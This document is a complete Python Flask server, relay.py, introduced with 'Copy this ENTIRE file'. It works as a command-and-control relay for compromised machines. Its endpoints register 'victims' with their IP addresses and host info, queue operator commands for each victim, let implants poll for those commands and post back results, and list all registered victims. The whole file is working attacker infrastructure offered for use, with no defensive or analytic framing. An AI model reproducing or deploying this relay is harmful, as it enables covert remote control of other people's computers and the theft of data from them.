# relay.py - Copy this ENTIRE file
from flask import Flask, request, jsonify
from flask_cors import CORS
from datetime import datetime
import json

app = Flask(__name__)
CORS(app)

# Storage
victims = {}
commands = {}
responses = {}

@app.route('/api/register', methods=['POST'])
def register():
    data = request.json
    vid = data.get('victim_id')
    if vid:
        victims[vid] = {
            'last_seen': datetime.now().isoformat(),
            'ip': request.remote_addr,
            'info': data.get('info', {})
        }
    return jsonify({'status': 'ok'})

@app.route('/api/send', methods=['POST'])
def send_command():
    data = request.json
    vid = data.get('victim_id')
    cmd = data.get('command')
    args = data.get('args', {})
    if vid and cmd:
        commands[vid] = {'command': cmd, 'args': args, 'timestamp': datetime.now().isoformat()}
    return jsonify({'status': 'sent'})

@app.route('/api/poll/<victim_id>', methods=['GET'])
def poll(victim_id):
    if victim_id in commands:
        cmd = commands[victim_id]
        del commands[victim_id]
        return jsonify(cmd)
    return '', 204

@app.route('/api/response', methods=['POST'])
def response():
    data = request.json
    vid = data.get('victim_id')
    resp = data.get('data')
    if vid and resp:
        responses[vid] = resp
    return jsonify({'status': 'ok'})

@app.route('/api/response/<victim_id>', methods=['GET'])
def get_response(victim_id):
    if victim_id in responses:
        resp = responses[victim_id]
        del responses[victim_id]
        return jsonify({'data': resp})
    return '', 204

@app.route('/api/victims', methods=['GET'])
def list_victims():
    return jsonify(list(victims.keys()))

@app.route('/api/victim_info/<victim_id>', methods=['GET'])
def victim_info(victim_id):
    if victim_id in victims:
        return jsonify(victims[victim_id])
    return jsonify({}), 404

@app.route('/health', methods=['GET'])
def health():
    return 'OK'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)